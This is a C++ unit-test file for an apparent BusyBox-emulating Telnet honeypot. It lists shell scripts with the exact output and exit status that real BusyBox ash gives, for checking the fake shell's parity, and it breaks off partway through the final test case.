// Parity with real BusyBox ash, case by case.
//
// The Telnet persona is a device running BusyBox 1.19.4, and a bot reads
// its shell's and applets' answers back. Each row is a script with the
// stdout, stderr and exit status that `busybox sh -c` gave for it (BusyBox
// 1.36.1, the version line of each usage text set to the persona's). The
// fake shell runs the same script through `sh -c` in the BusyBox persona
// and must give the same three things.
//
// Left out on purpose, as the device differs from a desktop BusyBox build:
// applets that run inside the shell (`type ls` says /bin/ls), bash being
// absent, and the answers of ps, df, free and ifconfig, which describe the
// device rather than the host.
//
// Changed to 1.19.4 where it differs: an applet's --help fails with status
// 1 there (libbb/appletlib.c sets xfunc_error_retval to EXIT_FAILURE before
// bb_show_usage); 1.36 exits 0. Its bb_show_usage also ends a usage with
// two newlines, keeps the space in "Usage: whoami ", and says "No help
// available." with a period.
//
// To add a case, run it through `env -i PATH=/usr/bin:/bin HOME=/root
// busybox sh -c` in an empty directory, with no input, and copy the three
// results here.

#include <arapuca/ssh/shell.hpp>
#include <arapuca/telnet/busybox.hpp>

#include <gtest/gtest.h>

#include <array>
#include <string>

namespace {

using arapuca::ssh::CommandRegistry;
using arapuca::ssh::Persona;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;
using arapuca::ssh::Vfs;

struct Case {
    const char* script;
    const char* out;
    const char* err;
    int status;
};

// clang-format off
constexpr auto kCases = std::to_array<Case>({
    {R"gold(nosuchcmd; echo $?)gold",
     R"gold(127
)gold",
     R"gold(sh: nosuchcmd: not found
)gold",
     0},
    {R"gold([ a == a ]; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold([[ a = a ]]; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(echo -e 'a\tb')gold",
     R"gold(a	b
)gold",
     R"gold()gold",
     0},
    {R"gold(echo 'a\nb')gold",
     R"gold(a\nb
)gold",
     R"gold()gold",
     0},
    {R"gold(echo -n x; echo y)gold",
     R"gold(xy
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $0)gold",
     R"gold(sh
)gold",
     R"gold()gold",
     0},
    {R"gold(echo {a,b})gold",
     R"gold({a,b}
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $'x\ty')gold",
     R"gold(x	y
)gold",
     R"gold()gold",
     0},
    {R"gold(x=hello; echo ${x:0:2})gold",
     R"gold(he
)gold",
     R"gold()gold",
     0},
    {R"gold(a=(1 2 3); echo ${a[1]})gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected "("
)gold",
     2},
    {R"gold(function f { echo hi; }; f)gold",
     R"gold(hi
)gold",
     R"gold()gold",
     0},
    {R"gold(f() { echo hi; }; f)gold",
     R"gold(hi
)gold",
     R"gold()gold",
     0},
    {R"gold(cat <<< hi)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected redirection
)gold",
     2},
    {R"gold(source /dev/null; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(declare -i x=1; echo $?)gold",
     R"gold(127
)gold",
     R"gold(sh: declare: not found
)gold",
     0},
    {R"gold(let x=1+1; echo $x)gold",
     R"gold(2
)gold",
     R"gold()gold",
     0},
    {R"gold(read -p 'x' v < /dev/null; echo $?)gold",
     R"gold(1
)gold",
     R"gold()gold",
     0},
    {R"gold(cd /nonexistent; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: cd: line 0: can't cd to /nonexistent: No such file or directory
)gold",
     0},
    {R"gold(if true; then echo x)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting "fi")
)gold",
     2},
    {R"gold(for i in 1 2; do echo $i)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting "done")
)gold",
     2},
    {R"gold(echo $((51*536+31)))gold",
     R"gold(27367
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $(( 1 / 0 )))gold",
     R"gold()gold",
     R"gold(sh: divide by zero
)gold",
     2},
    {R"gold(set -o pipefail; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(((x=1)); echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(case x in x) echo y;; esac)gold",
     R"gold(y
)gold",
     R"gold()gold",
     0},
    {R"gold(echo "$((2**3))")gold",
     R"gold(8
)gold",
     R"gold()gold",
     0},
    {R"gold(echo ${#x})gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(x=abc; echo ${x#a} ${x%c})gold",
     R"gold(bc ab
)gold",
     R"gold()gold",
     0},
    {R"gold(shopt -s extglob; echo $?)gold",
     R"gold(127
)gold",
     R"gold(sh: shopt: not found
)gold",
     0},
    {R"gold(echo "unterminated)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unterminated quoted string
)gold",
     2},
    {R"gold(local x=1)gold",
     R"gold()gold",
     R"gold(sh: local: line 0: not in a function
)gold",
     2},
    {R"gold(exit 3)gold",
     R"gold()gold",
     R"gold()gold",
     3},
    {R"gold())gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected ")"
)gold",
     2},
    {R"gold(echo `echo hi`)gold",
     R"gold(hi
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $(echo hi)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting ")")
)gold",
     2},
    {R"gold([ 1 -eq a ]; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: a: bad number
)gold",
     0},
    {R"gold(test -z; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $PPID | grep -c .)gold",
     R"gold(1
)gold",
     R"gold()gold",
     0},
    {R"gold(echo ${x:-def} ${y:=set} $y)gold",
     R"gold(def set set
)gold",
     R"gold()gold",
     0},
    {R"gold(echo ${undefined?not set})gold",
     R"gold()gold",
     R"gold(sh: undefined: not set
)gold",
     2},
    {R"gold(alias ll='ls -l'; alias ll)gold",
     R"gold(ll='ls -l'
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $SHELLOPTS.$BASHOPTS.)gold",
     R"gold(..
)gold",
     R"gold()gold",
     0},
    {R"gold(echo hi >& /dev/null; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(f() ( echo sub ); f)gold",
     R"gold(sub
)gold",
     R"gold()gold",
     0},
    {R"gold(select x in a; do break; done)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected "do"
)gold",
     2},
    {R"gold(echo ~root)gold",
     R"gold(/root
)gold",
     R"gold()gold",
     0},
    {R"gold(x=1 y=2; echo $x$y)gold",
     R"gold(12
)gold",
     R"gold()gold",
     0},
    {R"gold(until true; do :; done; echo done)gold",
     R"gold(done
)gold",
     R"gold()gold",
     0},
    {R"gold([ a = ]; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: =: argument expected
)gold",
     0},
    {R"gold([ a b c ]; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: b: unknown operand
)gold",
     0},
    {R"gold([ 1 -eq x ]; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: x: bad number
)gold",
     0},
    {R"gold([ a; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: missing ]
)gold",
     0},
    {R"gold(test a b; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: b: unknown operand
)gold",
     0},
    {R"gold([ = a ]; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: a: unknown operand
)gold",
     0},
    {R"gold([ ! a = ]; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: =: argument expected
)gold",
     0},
    {R"gold([ \( a ]; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: closing paren expected
)gold",
     0},
    {R"gold(test 1 -gt; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: -gt: argument expected
)gold",
     0},
    {R"gold([ a -a b c ]; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: c: unknown operand
)gold",
     0},
    {R"gold(test 1 -eq x; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: x: bad number
)gold",
     0},
    {R"gold(set -Z; echo x)gold",
     R"gold()gold",
     R"gold(sh: set: line 0: illegal option -Z
)gold",
     2},
    {R"gold(set -B; echo x)gold",
     R"gold()gold",
     R"gold(sh: set: line 0: illegal option -B
)gold",
     2},
    {R"gold(read -t 1 x </dev/null; echo $?)gold",
     R"gold(1
)gold",
     R"gold()gold",
     0},
    {R"gold(read -a x </dev/null; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: read: line 0: illegal option -a
)gold",
     0},
    {R"gold(type nosuch; echo $?)gold",
     R"gold(nosuch: not found
127
)gold",
     R"gold()gold",
     0},
    {R"gold(command -v nosuch; echo $?)gold",
     R"gold(127
)gold",
     R"gold()gold",
     0},
    {R"gold(command -v declare; echo $?)gold",
     R"gold(127
)gold",
     R"gold()gold",
     0},
    {R"gold(type declare; echo $?)gold",
     R"gold(declare: not found
127
)gold",
     R"gold()gold",
     0},
    {R"gold(f(){ local x=1; echo $x; }; f)gold",
     R"gold(1
)gold",
     R"gold()gold",
     0},
    {R"gold(exit foo; echo $?)gold",
     R"gold()gold",
     R"gold(sh: exit: line 0: Illegal number: foo
)gold",
     2},
    {R"gold(export -n X; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(echo "a\cb"; echo z)gold",
     R"gold(a\cb
z
)gold",
     R"gold()gold",
     0},
    {R"gold(shift 5; echo $?)gold",
     R"gold(1
)gold",
     R"gold()gold",
     0},
    {R"gold(shift x; echo $?)gold",
     R"gold()gold",
     R"gold(sh: shift: line 0: Illegal number: x
)gold",
     2},
    {R"gold(echo -n -e x; echo)gold",
     R"gold(x
)gold",
     R"gold()gold",
     0},
    {R"gold(echo -en x; echo)gold",
     R"gold(x
)gold",
     R"gold()gold",
     0},
    {R"gold(sh -c; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: -c requires an argument
)gold",
     0},
    {R"gold(sh /nope; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: can't open '/nope': No such file or directory
)gold",
     0},
    {R"gold(sh -c 'echo $0')gold",
     R"gold(sh
)gold",
     R"gold()gold",
     0},
    {R"gold(sh -c 'echo $0' name)gold",
     R"gold(name
)gold",
     R"gold()gold",
     0},
    {R"gold(sh -c 'nosuch'; echo $?)gold",
     R"gold(127
)gold",
     R"gold(sh: nosuch: not found
)gold",
     0},
    {R"gold(x=hello; echo ${x/l/L})gold",
     R"gold(heLlo
)gold",
     R"gold()gold",
     0},
    {R"gold(x=hello; echo ${!x})gold",
     R"gold()gold",
     R"gold(sh: syntax error: bad substitution
)gold",
     2},
    {R"gold(x=; echo ${x:?empty})gold",
     R"gold()gold",
     R"gold(sh: x: empty
)gold",
     2},
    {R"gold(echo ${#})gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $((3**2)))gold",
     R"gold(9
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $((1,2)))gold",
     R"gold(2
)gold",
     R"gold()gold",
     0},
    {R"gold(x=abc; echo $((x+1)))gold",
     R"gold(1
)gold",
     R"gold()gold",
     0},
    {R"gold(x=0x10; echo $((x+1)))gold",
     R"gold(17
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $(( 1 +)))gold",
     R"gold()gold",
     R"gold(sh: arithmetic syntax error
)gold",
     2},
    {R"gold(echo $(( (1 )))gold",
     R"gold()gold",
     R"gold(sh: syntax error: missing '))'
)gold",
     2},
    {R"gold(f() { return 3; }; f; echo $?)gold",
     R"gold(3
)gold",
     R"gold()gold",
     0},
    {R"gold(for 1 in a; do :; done)gold",
     R"gold()gold",
     R"gold(sh: syntax error: bad for loop variable
)gold",
     2},
    {R"gold(echo a >&x)gold",
     R"gold()gold",
     R"gold()gold",
     0},
    {R"gold(echo a >&2 2>&1)gold",
     R"gold()gold",
     R"gold(a
)gold",
     0},
    {R"gold(case a in)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting ")")
)gold",
     2},
    {R"gold(if)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting "then")
)gold",
     2},
    {R"gold(then)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected "then"
)gold",
     2},
    {R"gold(fi)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected "fi"
)gold",
     2},
    {R"gold(done)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected "done"
)gold",
     2},
    {R"gold(echo ok; ()gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting ")")
)gold",
     2},
    {R"gold({ echo)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting "}")
)gold",
     2},
    {R"gold(echo $((1 ? 2)))gold",
     R"gold()gold",
     R"gold(sh: malformed ?: operator
)gold",
     2},
    {R"gold(eval 'if'; echo $?)gold",
     R"gold()gold",
     R"gold(sh: eval: line 0: syntax error: unexpected end of file (expecting "then")
)gold",
     2},
    {R"gold(eval 'echo $((1/0))'; echo after)gold",
     R"gold()gold",
     R"gold(sh: eval: line 0: divide by zero
)gold",
     2},
    {R"gold(echo $LINENO)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold([ -n ]; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(echo hi &> /dev/null; wait; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(eval "x=; echo \${x:?e}")gold",
     R"gold()gold",
     R"gold(sh: eval: line 0: x: e
)gold",
     2},
    {R"gold(eval "echo \${x:0:1}")gold",
     R"gold(
)gold",
     R"gold()gold",
     0},
    {R"gold(eval "cd /x"; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: cd: line 0: can't cd to /x: No such file or directory
)gold",
     0},
    {R"gold(eval "nosuch"; echo $?)gold",
     R"gold(127
)gold",
     R"gold(sh: eval: line 0: nosuch: not found
)gold",
     0},
    {R"gold(f(){ echo ${x:0:1}; }; f)gold",
     R"gold(
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $((1 ? 2 :)))gold",
     R"gold()gold",
     R"gold(sh: arithmetic syntax error
)gold",
     2},
    {R"gold(echo $(( 1 ) ))gold",
     R"gold()gold",
     R"gold(sh: syntax error: missing '))'
)gold",
     2},
    {R"gold(case a in a)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting ")")
)gold",
     2},
    {R"gold(while)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting "do")
)gold",
     2},
    {R"gold(for x)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting "do")
)gold",
     2},
    {R"gold(for x in)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file
)gold",
     2},
    {R"gold({)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting "}")
)gold",
     2},
    {R"gold(if true; then :; else)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting "fi")
)gold",
     2},
    {R"gold(while :; do)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting "done")
)gold",
     2},
    {R"gold(x=1; [ \( $x = 1 \) ]; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(alias a=b; alias; alias a)gold",
     R"gold(a='b'
a='b'
)gold",
     R"gold()gold",
     0},
    {R"gold(if then)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected "then"
)gold",
     2},
    {R"gold(( ))gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected ")"
)gold",
     2},
    {R"gold([ ! -eq ]; echo $?)gold",
     R"gold(1
)gold",
     R"gold()gold",
     0},
    {R"gold([ -f = ]; echo $?)gold",
     R"gold(1
)gold",
     R"gold()gold",
     0},
    {R"gold([ ! = ]; echo $?)gold",
     R"gold(1
)gold",
     R"gold()gold",
     0},
    {R"gold([ "(" = ]; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: closing paren expected
)gold",
     0},
    {R"gold(test a -eq 1 -o b -eq 1; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: a: bad number
)gold",
     0},
    {R"gold(x=1a; echo $((x)))gold",
     R"gold()gold",
     R"gold(sh: arithmetic syntax error
)gold",
     2},
    {R"gold(x=08; echo $((x)))gold",
     R"gold()gold",
     R"gold(sh: arithmetic syntax error
)gold",
     2},
    {R"gold(x=' 5'; echo $((x)))gold",
     R"gold(5
)gold",
     R"gold()gold",
     0},
    {R"gold(x=0x1f; echo $((x+1)))gold",
     R"gold(32
)gold",
     R"gold()gold",
     0},
    {R"gold(set -E; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(set -o nolog; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: set: line 0: illegal option -o nolog
)gold",
     0},
    {R"gold(set -u; echo $zz; echo after)gold",
     R"gold()gold",
     R"gold(sh: zz: parameter not set
)gold",
     2},
    {R"gold(echo '\101' '\0101' '\x41' '\E')gold",
     R"gold(\101 \0101 \x41 \E
)gold",
     R"gold()gold",
     0},
    {R"gold(echo $(( )))gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(exit -1)gold",
     R"gold()gold",
     R"gold(sh: exit: line 0: Illegal number: -1
)gold",
     2},
    {R"gold(exit +1)gold",
     R"gold()gold",
     R"gold(sh: exit: line 0: Illegal number: +1
)gold",
     2},
    {R"gold(echo $((1 ? 2 : 3)))gold",
     R"gold(2
)gold",
     R"gold()gold",
     0},
    {R"gold(shift -1; echo $?)gold",
     R"gold()gold",
     R"gold(sh: shift: line 0: Illegal number: -1
)gold",
     2},
    {R"gold(export -n x; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(export -z; echo $?)gold",
     R"gold()gold",
     R"gold(sh: export: line 0: illegal option -z
)gold",
     2},
    {R"gold(local x; echo $?)gold",
     R"gold()gold",
     R"gold(sh: local: line 0: not in a function
)gold",
     2},
    {R"gold(read -z; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: read: line 0: illegal option -z
)gold",
     0},
    {R"gold(return; echo $?)gold",
     R"gold()gold",
     R"gold()gold",
     0},
    {R"gold(return x; echo $?)gold",
     R"gold()gold",
     R"gold(sh: return: line 0: Illegal number: x
)gold",
     2},
    {R"gold(f(){ return x; }; f; echo $?)gold",
     R"gold()gold",
     R"gold(sh: return: line 0: Illegal number: x
)gold",
     2},
    {R"gold(break; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(break 0; echo $?)gold",
     R"gold()gold",
     R"gold(sh: break: line 0: Illegal number: 0
)gold",
     2},
    {R"gold(for i in 1; do break x; done; echo $?)gold",
     R"gold()gold",
     R"gold(sh: break: line 0: Illegal number: x
)gold",
     2},
    {R"gold(continue; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(exit 300)gold",
     R"gold()gold",
     R"gold()gold",
     44},
    {R"gold(cd /etc/passwd; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: cd: line 0: can't cd to /etc/passwd: Not a directory
)gold",
     0},
    {R"gold(cd a b; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: cd: line 0: can't cd to a: No such file or directory
)gold",
     0},
    {R"gold(unset HOME; cd; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(unset OLDPWD; cd -; echo $?)gold",
     R"gold(/root
0
)gold",
     R"gold()gold",
     0},
    {R"gold(OLDPWD=; cd -; echo $?)gold",
     R"gold(/root
0
)gold",
     R"gold()gold",
     0},
    {R"gold(alias nx; echo $?)gold",
     R"gold(1
)gold",
     R"gold(alias: nx not found
)gold",
     0},
    {R"gold(unalias nx; echo $?)gold",
     R"gold(1
)gold",
     R"gold(unalias: nx not found
)gold",
     0},
    {R"gold(kill; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: you need to specify whom to kill
)gold",
     0},
    {R"gold(kill -9; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: you need to specify whom to kill
)gold",
     0},
    {R"gold(kill %1; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: kill: line 0: %1: no such job
)gold",
     0},
    {R"gold(kill -z 1; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: bad signal name 'z'
)gold",
     0},
    {R"gold(kill abc; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: invalid number 'abc'
)gold",
     0},
    {R"gold(kill 999999; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: can't kill pid 999999: No such process
)gold",
     0},
    {R"gold(hash nosuch; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: hash: line 0: nosuch: not found
)gold",
     0},
    {R"gold(readonly x=1; x=2; echo $?)gold",
     R"gold()gold",
     R"gold(sh: x: is read only
)gold",
     2},
    {R"gold(readonly 1x; echo $?)gold",
     R"gold()gold",
     R"gold(sh: readonly: line 0: 1x: bad variable name
)gold",
     2},
    {R"gold(export 1x; echo $?)gold",
     R"gold()gold",
     R"gold(sh: export: line 0: 1x: bad variable name
)gold",
     2},
    {R"gold(unset 1x; echo $?)gold",
     R"gold()gold",
     R"gold(sh: unset: line 0: 1x: bad variable name
)gold",
     2},
    {R"gold(x=1; readonly x; unset x; echo $?)gold",
     R"gold()gold",
     R"gold(sh: unset: line 0: x: is read only
)gold",
     2},
    {R"gold(printf; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: usage: printf FORMAT [ARGUMENT...]
)gold",
     0},
    {R"gold(printf "%d\n" abc; echo $?)gold",
     R"gold(0
1
)gold",
     R"gold(sh: invalid number 'abc'
)gold",
     0},
    {R"gold(let; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: let: line 0: expression expected
)gold",
     0},
    {R"gold(let 1/0; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: let: line 0: divide by zero
)gold",
     0},
    {R"gold(umask abc; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: umask: line 0: illegal mode: abc
)gold",
     0},
    {R"gold(umask 999; echo $?)gold",
     R"gold(2
)gold",
     R"gold(sh: umask: line 0: illegal mode: 999
)gold",
     0},
    {R"gold(command nosuch; echo $?)gold",
     R"gold(127
)gold",
     R"gold(sh: nosuch: not found
)gold",
     0},
    {R"gold(exec nosuch; echo $?)gold",
     R"gold()gold",
     R"gold(sh: exec: line 0: nosuch: not found
)gold",
     127},
    {R"gold(. /nx; echo $?)gold",
     R"gold()gold",
     R"gold(sh: .: line 0: can't open '/nx': No such file or directory
)gold",
     2},
    {R"gold(echo > /nx/y; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: can't create /nx/y: nonexistent directory
)gold",
     0},
    {R"gold(cat < /nx; echo $?)gold",
     R"gold(1
)gold",
     R"gold(sh: can't open /nx: no such file
)gold",
     0},
    {R"gold(echo $((1/0)))gold",
     R"gold()gold",
     R"gold(sh: divide by zero
)gold",
     2},
    {R"gold(echo $((1?2)))gold",
     R"gold()gold",
     R"gold(sh: malformed ?: operator
)gold",
     2},
    {R"gold(echo $((08)))gold",
     R"gold()gold",
     R"gold(sh: arithmetic syntax error
)gold",
     2},
    {R"gold(x=1+1; echo $((x)))gold",
     R"gold(2
)gold",
     R"gold()gold",
     0},
    {R"gold(x=5; echo $((x++)) $x)gold",
     R"gold(5 6
)gold",
     R"gold()gold",
     0},
    {R"gold(x=abc; echo $((x)))gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(set -B; echo $?)gold",
     R"gold()gold",
     R"gold(sh: set: line 0: illegal option -B
)gold",
     2},
    {R"gold(set -c; echo $?)gold",
     R"gold()gold",
     R"gold(sh: set: line 0: illegal option -c
)gold",
     2},
    {R"gold(echo $'a\tb')gold",
     R"gold(a	b
)gold",
     R"gold()gold",
     0},
    {R"gold(x=hello; echo ${x^^})gold",
     R"gold()gold",
     R"gold(sh: syntax error: bad substitution
)gold",
     2},
    {R"gold(echo ${#x} ${x:-d})gold",
     R"gold(0 d
)gold",
     R"gold()gold",
     0},
    {R"gold(function f { echo f; }; f)gold",
     R"gold(f
)gold",
     R"gold()gold",
     0},
    {R"gold([[ a == a ]] && echo y)gold",
     R"gold(y
)gold",
     R"gold()gold",
     0},
    {R"gold(echo a &> /dev/null; echo b)gold",
     R"gold(b
)gold",
     R"gold()gold",
     0},
    {R"gold(echo a |& cat)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected "&"
)gold",
     2},
    {R"gold(x=(1 2))gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected "("
)gold",
     2},
    {R"gold(((1+1)) && echo y)gold",
     R"gold()gold",
     R"gold(sh: 1+1: not found
)gold",
     127},
    {R"gold(for ((i=0;i<2;i++)); do echo $i; done)gold",
     R"gold()gold",
     R"gold(sh: syntax error: bad for loop variable
)gold",
     2},
    {R"gold(declare -x A=1)gold",
     R"gold()gold",
     R"gold(sh: declare: not found
)gold",
     127},
    {R"gold(source /dev/null && echo s)gold",
     R"gold(s
)gold",
     R"gold()gold",
     0},
    {R"gold(echo -e "a\tb")gold",
     R"gold(a	b
)gold",
     R"gold()gold",
     0},
    {R"gold(echo "a\tb")gold",
     R"gold(a\tb
)gold",
     R"gold()gold",
     0},
    {R"gold(echo -n x; echo)gold",
     R"gold(x
)gold",
     R"gold()gold",
     0},
    {R"gold([ a ]; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold([ ! ]; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold([ -z ]; echo $?)gold",
     R"gold(0
)gold",
     R"gold()gold",
     0},
    {R"gold(true
cd /x)gold",
     R"gold()gold",
     R"gold(sh: cd: line 1: can't cd to /x: No such file or directory
)gold",
     2},
    {R"gold(f() { cd /x; }; f)gold",
     R"gold()gold",
     R"gold(sh: cd: line 0: can't cd to /x: No such file or directory
)gold",
     2},
    {R"gold(eval "(")gold",
     R"gold()gold",
     R"gold(sh: eval: line 0: syntax error: unexpected end of file (expecting ")")
)gold",
     2},
    {R"gold(eval "cd /x")gold",
     R"gold()gold",
     R"gold(sh: cd: line 0: can't cd to /x: No such file or directory
)gold",
     2},
    {R"gold(eval nosuch)gold",
     R"gold()gold",
     R"gold(sh: eval: line 0: nosuch: not found
)gold",
     127},
    {R"gold(set -u; echo $zz)gold",
     R"gold()gold",
     R"gold(sh: zz: parameter not set
)gold",
     2},
    {R"gold(echo ${zz?})gold",
     R"gold()gold",
     R"gold(sh: zz: parameter not set
)gold",
     2},
    {R"gold(echo ${zz:?})gold",
     R"gold()gold",
     R"gold(sh: zz: parameter not set or null
)gold",
     2},
    {R"gold(echo ${zz?boom})gold",
     R"gold()gold",
     R"gold(sh: zz: boom
)gold",
     2},
    {R"gold(if true; then echo)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting "fi")
)gold",
     2},
    {R"gold(case x in)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting ")")
)gold",
     2},
    {R"gold(echo $(echo)gold",
     R"gold()gold",
     R"gold(sh: syntax error: unexpected end of file (expecting ")")
)gold",
     2},
    {R"gold(x=1; x+=2; echo $x)gold",
     R"gold(1
)gold",
     R"gold(sh: x+=2: not found
)gold",
     0},
    {R"gold(alias ll="ls -l"; alias)gold",
     R"gold(ll='ls -l'
)gold",
     R"gold()gold",
     0},
    {R"gold(alias a=b; alias a)gold",
     R"gold(a='b'
)gold",
     R"gold()gold",
     0},
    {R"gold(command -V cd)gold",
     R"gold(cd is a shell builtin
)gold",
     R"gold()gold",
     0},
    {R"gold(printf "%s\n" a b)gold",
     R"gold(a
b
)gold",
     R"gold()gold",
     0},
    {R"gold(trap)gold",
     R"gold()gold",
     R"gold()gold",
     0},
    {R"gold(cat /nx)gold",
     R"gold()gold",
     R"gold(cat: can't open '/nx': No such file or directory
)gold",
     1},
    {R"gold(cat /etc)gold",
     R"gold()gold",
     R"gold(cat: read error: Is a directory
)gold",
     1},
    {R"gold(ls /nx)gold",
     R"gold()gold",
     R"gold(ls: /nx: No such file or directory
)gold",
     1},
    {R"gold(ls -z)gold",
     R"gold()gold",
     R"gold(ls: invalid option -- 'z'
BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: ls [-1AaCxdLHRFplinshrSXvctu] [-w WIDTH] [FILE]...

List directory contents

	-1	One column output
	-a	Include names starting with .
	-A	Like -a, but exclude . and ..
	-x	List by lines
	-d	List directory names, not contents
	-L	Follow symlinks
	-H	Follow symlinks on command line
	-R	Recurse
	-p	Append / to directory names
	-F	Append indicator (one of */=@|) to names
	-l	Long format
	-i	List inode numbers
	-n	List numeric UIDs and GIDs instead of names
	-s	List allocated blocks
	-lc	List ctime
	-lu	List atime
	--full-time	List full date/time
	-h	Human readable sizes (1K 243M 2G)
	--group-directories-first
	-S	Sort by size
	-X	Sort by extension
	-v	Sort by version
	-t	Sort by mtime
	-tc	Sort by ctime
	-tu	Sort by atime
	-r	Reverse sort order
	-w N	Format N columns wide
	--color[={always,never,auto}]

)gold",
     1},
    {R"gold(rm /nx)gold",
     R"gold()gold",
     R"gold(rm: can't remove '/nx': No such file or directory
)gold",
     1},
    {R"gold(rm -z)gold",
     R"gold()gold",
     R"gold(rm: invalid option -- 'z'
BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

Usage: rm [-irf] FILE...

Remove (unlink) FILEs

	-i	Always prompt before removing
	-f	Never prompt
	-R,-r	Recurse

)gold",
     1},
    {R"gold(rm)gold",
     R"gold()gold",
     R"gold(BusyBox v1.19.4 (2018-11-15 13:19:42 CST) multi-call binary.

